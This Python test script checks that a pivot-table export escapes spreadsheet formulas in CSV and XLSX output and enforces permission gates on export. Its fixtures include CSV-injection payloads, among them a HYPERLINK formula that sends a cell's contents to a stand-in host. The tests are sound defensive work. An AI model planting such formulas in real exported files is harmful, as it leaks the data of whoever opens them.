#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-or-later
"""T2411 (part 25/28 additions) -- pivot: export neutralises formulas, asks allowExport
for record/scoped contexts; the aggregate cores also subtract widget-hidden columns.
  python3 backend/scripts/test_pivot_export_gates.py
"""
import os, sys, io, csv
ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, ROOT)
from fastapi import HTTPException                       # noqa: E402
from backend import router_pivot as P                    # noqa: E402

PASS, FAIL = 0, []
def check(l, c, x=None):
    global PASS
    if c: PASS += 1
    else: FAIL.append(l + ('' if x is None else f' [{x}]'))

data = {"categories": ["=evil", "ok"], "metrics": [{"label": "@m", "data": [1, -5]}], "totals": [-4]}
out = P._pivot_csv(data, {"rowsLabel": "=r"}).decode("utf-8").lstrip("\ufeff")
rows = list(csv.reader(io.StringIO(out)))
check('csv: header and label neutralised', rows[0] == ["'=r", "'@m"] and rows[1][0] == "'=evil", rows[:2])
check('csv: numbers stay numbers', rows[1][1] == "1" and rows[2][1] == "-5", rows)
try:
    from openpyxl import load_workbook
    ws = load_workbook(io.BytesIO(P._pivot_xlsx(data, {"rowsLabel": "=r"}))).active
    check('xlsx: "=evil" is a string cell', ws["A2"].data_type == "s" and ws["A2"].value == "=evil", (ws["A2"].data_type, ws["A2"].value))
    check('xlsx: header "=r" is a string cell', ws["A1"].data_type == "s")
except ImportError:
    print("SKIP xlsx")

# T2455 (R2-12): a metric VALUE can be text too (min/max over a formula or rollup that yields text)
evil = {"categories": ["a"], "metrics": [{"label": "m", "data": ['=HYPERLINK("http://x/?"&A1,"y")']}, {"label": "n", "data": [-5]}],
        "totals": ["@SUM(1)", "-7"]}
rows = list(csv.reader(io.StringIO(P._pivot_csv(evil, {}).decode("utf-8").lstrip("\ufeff"))))
check('csv: a text VALUE that starts a formula is neutralised', rows[1][1].startswith("'=HYPERLINK"), rows[1])
check('csv: ...in the Total row too, numberish text left alone', rows[2][1] == "'@SUM(1)" and rows[2][2] == "-7", rows[2])
check('csv: a number value is still a number', rows[1][2] == "-5", rows[1])
try:
    from openpyxl import load_workbook
    ws = load_workbook(io.BytesIO(P._pivot_xlsx(evil, {}))).active
    check('xlsx: a text VALUE is a string cell, not a formula', ws["B2"].data_type == "s", (ws["B2"].data_type, ws["B2"].value))
except ImportError:
    print("SKIP xlsx")

class Stop(Exception): pass
USER = {'tenant_id': 't', 'session': {'login': 'a@x'}, 'user': {'roles': ['role1']}}
def run(ctx, allow, body, open_=False):
    # T2455: the pivot export runs the table export's gate (router_export._require_export_context)
    import backend.router_export as E
    E._perm_resolve_op_context = lambda *a, **k: ctx
    E._perm_widget_op_allowed = lambda cur, w, op: allow
    E._perm_record_op_allowed = lambda cur, ws, op: allow
    E._require_export_table = E._require_record_export_table = lambda *a: None
    P._pivot_aggregate = lambda *a, **k: (_ for _ in ()).throw(Stop())
    import backend.bulk_guard as BG
    BG.create_open_without_widget = lambda cur: open_
    class Req: headers = {}
    try:
        P.pivot_export('5', Req(), dict(body, format='csv'), USER); return 200
    except Stop: return 'passed'
    except HTTPException as e: return e.status_code
check('record context, allowExport off -> 403', run(('record', [{}]), False, {}) == 403)
check('record context, allowExport on passes', run(('record', [{}]), True, {}) == 'passed')
check('scoped without widget, ordinary role -> 403', run(('scoped', None), True, {'scopeRowIds': [1]}) == 403)
check('scoped without widget, owner/designer passes', run(('scoped', None), True, {'scopeRowIds': [1]}, open_=True) == 'passed')

src = open(os.path.join(ROOT, 'backend', 'router_pivot.py')).read()
for name in ('router_pivot', 'router_chart', 'router_aggregate'):
    t = open(os.path.join(ROOT, 'backend', name + '.py')).read()
    check(f'{name}: widget-hidden columns are part of the blocked set', '_perm_hidden_cols(current, body.get("pageId"), body.get("widgetId"))' in t)
print(f"{PASS} passed, {len(FAIL)} failed")
for f in FAIL: print('FAIL: ' + f)
sys.exit(1 if FAIL else 0)
